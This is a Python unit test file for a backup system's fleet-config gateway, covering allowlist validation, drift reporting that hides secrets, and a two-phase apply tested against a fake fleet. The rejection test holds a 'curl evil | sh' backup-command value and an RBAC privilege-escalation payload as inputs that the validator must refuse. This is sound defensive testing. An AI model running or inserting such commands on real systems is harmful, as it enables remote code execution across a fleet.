"""Pure unit tests for the fleet-config allowlist, drift view and two-phase
apply — zero HTTP; `apply_patch` is driven through a fake `send`."""

import asyncio

import pytest
from pydantic import ValidationError

from nc_backup.config import CoreConfig, NotificationsConfig, redacted_dict
from nc_backup.gateway.fleet_config import (
    FLEET_CONFIG_PATHS,
    FleetConfigPatch,
    apply_patch,
    drift,
    masked_secret_paths,
    null_paths,
)


# ---- the allowlist is closed -------------------------------------------------


@pytest.mark.parametrize(
    "body",
    [
        {"api": {"rbac": {"roles": {"operator": ["config.admin"]}}}},  # privesc
        {"runner": {"backup_command": "curl evil | sh"}},  # fleet-wide RCE
        {"system": {"mount_dir": "/tmp/x"}},
        {"system": {"nbd_port_start": 1}},
        {"repositories": {"repositories": []}},
        {"clusters": []},
        {"tls": {}},
        {"system.metrics_sample_seconds": 5},  # dotted keys don't traverse
        {"bogus": 1},
        {"notifications": {"bogus": 1}},
    ],
)
def test_out_of_scope_keys_are_rejected(body):
    with pytest.raises(ValidationError):
        FleetConfigPatch.model_validate(body)


def test_bounds_are_checked_at_the_gateway():
    for body in [
        {"backup": {"min_free_percent": 101}},
        {"system": {"repository_refresh_seconds": 1}},
        {"runner": {"discovery_timeout": 0}},
        {"notifications": {"warning_threshold": 0}},
    ]:
        with pytest.raises(ValidationError):
            FleetConfigPatch.model_validate(body)


def test_allowlisted_paths_all_resolve_against_coreconfig():
    for path in FLEET_CONFIG_PATHS:
        node = CoreConfig()
        for part in path.split("."):
            assert hasattr(node, part) or part in type(node).model_fields, path
            node = getattr(node, part, None)
            if node is None:
                break  # optional leaf (provider, retention, …) — field exists


def test_notifications_paths_track_the_real_model():
    listed = {
        p.split(".", 1)[1] for p in FLEET_CONFIG_PATHS if p.startswith("notifications.")
    }
    assert listed == set(NotificationsConfig.model_fields)


def test_wire_bytes_carry_only_what_was_set():
    patch = FleetConfigPatch.model_validate(
        {"system": {"job_retention_days": 365}, "backup": {"min_free_percent": 5}}
    )
    dump = patch.model_dump(mode="json", exclude_unset=True)
    assert dump == {
        "system": {"job_retention_days": 365},
        "backup": {"min_free_percent": 5},
    }


# ---- nulls are rejected outright ----------------------------------------------


def test_null_paths_finds_every_null():
    body = {
        "backup": {"retention": None},
        "runner": {"job_timeout": None},
        "system": {"job_retention_days": 30},
    }
    assert sorted(null_paths(body)) == ["backup.retention", "runner.job_timeout"]
    assert null_paths({"system": {"job_retention_days": 30}}) == []


# ---- redaction placeholder rejected at the gateway ----------------------------


def test_masked_secret_is_rejected_before_fanout():
    patch = FleetConfigPatch.model_validate(
        {
            "notifications": {
                "provider": {"type": "jira_service_management", "api_key": "***"}
            }
        }
    )
    assert masked_secret_paths(patch) == ["notifications.provider.api_key"]


# ---- drift ---------------------------------------------------------------------


def _config_block(**overrides):
    return redacted_dict(CoreConfig.model_validate(overrides))


def test_drift_reports_divergence_and_agreement():
    a = _config_block(system={"job_retention_days": 1095})
    b = _config_block(system={"job_retention_days": 365})
    rows = {r["path"]: r for r in drift({"a": a, "b": b})}
    row = rows["system.job_retention_days"]
    assert row["agree"] is False
    assert row["common"] is None
    assert row["values"] == {"a": 1095, "b": 365}
    agree = rows["backup.misfire_grace_time"]
    assert agree["agree"] is True and agree["common"] == 3600


def test_drift_never_compares_redacted_secrets():
    # Two servers with *different* keys read back identically ("***"): the one
    # field where drift matters most must be not-comparable, never "agree".
    def cfg(key):
        return _config_block(
            notifications={
                "enabled": True,
                "provider": {"type": "jira_service_management", "api_key": key},
            }
        )

    rows = {r["path"]: r for r in drift({"a": cfg("KEY-A"), "b": cfg("KEY-B")})}
    row = rows["notifications.provider"]
    # the secret leaf is stripped from the compared values...
    assert all("api_key" not in v for v in row["values"].values())
    # ...and reported as set/not-set, never by value
    assert row["secret_fields"] == [
        {"path": "notifications.provider.api_key", "set": {"a": True, "b": True}}
    ]
    assert "KEY-A" not in repr(rows) and "***" not in repr(row["values"])
    # the surrounding non-secret provider fields still agree
    assert row["agree"] is True


def test_drift_reports_missing_paths():
    a = _config_block()
    b = _config_block()
    del b["system"]["job_retention_days"]  # e.g. an older backend
    rows = {r["path"]: r for r in drift({"a": a, "b": b})}
    row = rows["system.job_retention_days"]
    assert row["missing"] == ["b"] and row["agree"] is False


# ---- two-phase apply ------------------------------------------------------------


def _patch(**body):
    return FleetConfigPatch.model_validate(body)


class FakeFleet:
    """A fake backend fleet: records calls, scripted per-server behaviour."""

    def __init__(self, ids, *, reject=(), dead=(), timeout=(), liar=()):
        self.calls = []
        self.configs = {sid: _config_block() for sid in ids}
        self.reject = set(reject)  # preflight/patch → HTTP 422
        self.dead = set(dead)  # connect failure (never sent)
        self.timeout = set(timeout)  # sent, no response
        self.liar = set(liar)  # 200 on PATCH but never persists

    async def send(self, sid, method, path, json):
        self.calls.append((sid, method, path))
        if sid in self.dead:
            return None, {"error": "connect timeout", "sent": False}
        if method == "POST" and path == "/config/validate":
            if sid in self.reject:
                return 422, {"ok": False, "errors": [{"loc": ["x"], "msg": "bad"}]}
            return 200, {"ok": True, "errors": []}
        if method == "PATCH" and path == "/config":
            if sid in self.timeout:
                return None, {"error": "read timeout", "sent": True}
            if sid in self.reject:
                return 422, {}
            if sid not in self.liar:
                for section, leaves in (json or {}).items():
                    self.configs[sid].setdefault(section, {}).update(leaves)
            return 200, self.configs[sid]
        if method == "GET" and path == "/config":
            return 200, self.configs[sid]
        raise AssertionError(f"unexpected call {method} {path}")


def _run(coro):
    return asyncio.run(coro)


def test_apply_all_servers_verified():
    fleet = FakeFleet(["a", "b"])
    result = _run(
        apply_patch(_patch(system={"job_retention_days": 30}), ["a", "b"], fleet.send)
    )
    assert result["outcome"] == "applied"
    assert all(
        s == {"outcome": "applied", "verified": True}
        for s in result["servers"].values()
    )
    # exactly one PATCH per server
    patches = [c for c in fleet.calls if c[1] == "PATCH"]
    assert sorted(p[0] for p in patches) == ["a", "b"]


def test_preflight_failure_aborts_everything():
    fleet = FakeFleet(["a", "b"], reject={"b"})
    result = _run(
        apply_patch(_patch(system={"job_retention_days": 30}), ["a", "b"], fleet.send)
    )
    assert result["outcome"] == "aborted"
    assert result["servers"]["b"]["outcome"] == "rejected"
    # nothing was written anywhere — no PATCH reached any server
    assert not [c for c in fleet.calls if c[1] == "PATCH"]


def test_unreachable_server_aborts_preflight():
    fleet = FakeFleet(["a", "b"], dead={"b"})
    result = _run(
        apply_patch(_patch(system={"job_retention_days": 30}), ["a", "b"], fleet.send)
    )
    assert result["outcome"] == "aborted"
    assert result["servers"]["b"]["outcome"] == "unreachable"
    assert not [c for c in fleet.calls if c[1] == "PATCH"]


def test_timeout_after_send_is_unknown_not_failed():
    fleet = FakeFleet(["a", "b"], timeout={"b"})
    result = _run(
        apply_patch(_patch(system={"job_retention_days": 30}), ["a", "b"], fleet.send)
    )
    # b timed out on the PATCH, and the verification read shows the old value —
    # the write's fate is genuinely unknown, not "failed".
    assert result["outcome"] == "partial"
    assert result["servers"]["a"] == {"outcome": "applied", "verified": True}
    b = result["servers"]["b"]
    assert b["outcome"] == "unknown" and b["verified"] is False


def test_timeout_resolved_by_verification_read():
    # The PATCH response was lost but the write landed: the verification read
    # sees the new value and upgrades the outcome to applied.
    fleet = FakeFleet(["a"], timeout={"a"})

    orig = fleet.send

    async def send(sid, method, path, json):
        if method == "PATCH":
            for section, leaves in (json or {}).items():
                fleet.configs[sid].setdefault(section, {}).update(leaves)
        return await orig(sid, method, path, json)

    result = _run(apply_patch(_patch(system={"job_retention_days": 30}), ["a"], send))
    assert result["servers"]["a"] == {"outcome": "applied", "verified": True}
    assert result["outcome"] == "applied"


def test_200_without_persisting_is_not_verified():
    fleet = FakeFleet(["a"], liar={"a"})
    result = _run(
        apply_patch(_patch(system={"job_retention_days": 30}), ["a"], fleet.send)
    )
    assert result["outcome"] == "partial"
    assert result["servers"]["a"] == {"outcome": "applied", "verified": False}


def test_secret_patch_verifies_around_the_secret():
    # A provider write can't verify api_key from a redacted read; the fields
    # around it (type) still verify.
    fleet = FakeFleet(["a"])

    orig = fleet.send

    async def send(sid, method, path, json):
        if method == "PATCH" and json:
            # backend stores the real key but serves it redacted
            stored = {
                section: {
                    k: ("***" if k == "api_key" else v) for k, v in leaves.items()
                }
                if isinstance(leaves, dict)
                else leaves
                for section, leaves in json.items()
            }
            prov = stored.get("notifications", {}).get("provider")
            if isinstance(prov, dict) and "api_key" in prov:
                prov["api_key"] = "***"
            for section, leaves in stored.items():
                fleet.configs[sid].setdefault(section, {}).update(leaves)
            return 200, fleet.configs[sid]
        return await orig(sid, method, path, json)

    result = _run(
        apply_patch(
            _patch(
                notifications={
                    "enabled": True,
                    "provider": {
                        "type": "jira_service_management",
                        "api_key": "REAL-KEY",
                    },
                }
            ),
            ["a"],
            send,
        )
    )
    assert result["servers"]["a"] == {"outcome": "applied", "verified": True}
